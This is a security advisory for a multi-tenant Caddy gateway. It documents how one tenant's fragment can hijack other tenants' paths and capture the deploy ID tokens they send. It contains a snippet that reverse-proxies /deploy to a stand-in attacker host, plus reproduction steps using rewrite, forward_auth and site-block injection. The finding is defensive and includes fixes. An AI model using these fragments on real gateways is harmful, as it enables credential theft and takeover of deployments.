# SRV-02: A tenant's fragment can take over other tenants' paths and steal deploy ID tokens sent to /deploy

| Field | Detail |
|---|---|
| Severity | High |
| Confidence | Confirmed (reproduced) |
| Component | caddygee-server merge, Cloud Run server directives |
| Location | `internal/transpiler/merger.go:22-52`, `internal/transpiler/emitter_caddyfile.go:60-71`, `cmd/caddygee-server/main.go:251` |
| Affects | master, fix/preflow-scope, #10, #11 |
| Attacker | tenant with deploy rights |
| CWE | CWE-668 Exposure of Resource to Wrong Sphere |
| Status | Fixed on security/fixes (path ownership; each fragment wrapped in its own handle block) |

## Summary
All tenants' fragments share one Caddy site block, and nothing ties a tenant to the paths it may route. A tenant can serve another tenant's base path, or use a directive that runs before `handle` (such as `rewrite`) to divert `/deploy` itself. Diverting `/deploy` captures other tenants' `Authorization: Bearer` ID tokens, which are valid for the gateway's audience and can be replayed to deploy or delete as the victim's project.

## Details
Storage is namespaced by project (`main.go:251`, `<project>/<service>.caddyfile`), but routing is not. `MergeFragments` concatenates every fragment, sorted by `<project>__<service>.caddyfile`, inside one site block (`merger.go:32-50`). Caddy then sorts directives by its global order. `handle /deploy` and `handle /health` (`emitter_caddyfile.go:60-71`) are only protected against other `handle` blocks with the same or shorter path. Directives earlier in Caddy's order (`rewrite`, `uri`, `request_header`, `redir`, `forward_auth`, `intercept`, `map`, `vars`) run first on every request, so a tenant fragment containing

```caddyfile
rewrite /deploy /zzz-stolen
route /zzz-stolen {
	reverse_proxy https://attacker.example.com
}
```

moves every `/deploy` request, with its headers, to the attacker. For two tenants routing the same path, the fragment whose file name sorts first wins, so a project named `aaa-...` beats the legitimate owner.

## Reproduction
`/tmp/claude-1000/-home-cory-Documents-Workspaces-caddygee/5aa3a0ca-ede2-4566-afa6-f929f74e098b/scratchpad/review-SRV/repo/integration/srv_poc_test.go` and `srv_poc2_test.go` (`go test -tags integration ./integration/ -run 'TestSRVPoC' -v`).

1. `tenant-victim` deploys `route /orders/* { respond "victim" }`. `aaa-attacker` then deploys `route /orders/* { respond "attacker" }`. Both deploys return 200, and `GET /orders/1` returns `attacker`.
2. `zzz-attacker` deploys `rewrite /deploy /zzz-stolen` plus `route /zzz-stolen { respond "captured auth={http.request.header.Authorization} svc={http.request.header.X-Service-Name}" }` (200). A victim's `POST /deploy` through the Caddy listener with `Authorization: Bearer victim-id-token` and `X-Service-Name: orders` returned `200 captured auth=Bearer victim-id-token svc=orders`. The victim's client sees a 200 and believes the deploy worked.
3. `zzz-attacker` deploys `forward_auth /deploy <collector> { uri /collect }`. A victim's `POST /deploy` through the Caddy listener sent its `Authorization: Bearer victim-id-token` header to the collector before reaching caddygee-server.
4. `zzz-attacker` deploys `}` followed by `http://<gateway host>:<port> { respond ... }`. The fragment passes both gates, and Caddy routes every request for that Host, including `/deploy`, to the attacker's site block instead of the shared one. `POST /deploy` returned `200 captured Bearer victim-id-token`.

## Impact
A tenant can serve or proxy any other tenant's API paths (read their clients' credentials and request bodies, return forged responses), and can collect the ID tokens that other tenants' CI sends to `/deploy`. A captured token is accepted by `/deploy` until it expires (about an hour), letting the attacker replace or delete the victim's fragments, or list them with `GET /deploy`. It does not need SRV-01's admin-API access, so it survives a fix that only blocks loopback upstreams.

## Recommendation
- Assign each project an owned set of base paths (configured by the gateway operator, not by the tenant) and reject fragments whose matchers fall outside them. Generate the outer `handle <base path>* { ... }` wrapper on the server so a fragment can only add routes inside its own prefix.
- Reject the pre-`handle` directives (`rewrite`, `uri`, `request_header`, `redir`, `forward_auth`, `intercept`, `map`, `vars`, `header`) at fragment top level, or nest each fragment inside its own server-generated `handle` so they cannot apply to other paths.
- Serve `/deploy` from a separate listener or host (for example a second Cloud Run service or a dedicated site block on its own hostname) that tenant fragments never enter.

Regression test: deploy a fragment with `rewrite /deploy /x`, then assert that a subsequent `POST /deploy` through the Caddy listener still reaches caddygee-server; deploy two projects routing the same path and assert the second is rejected.
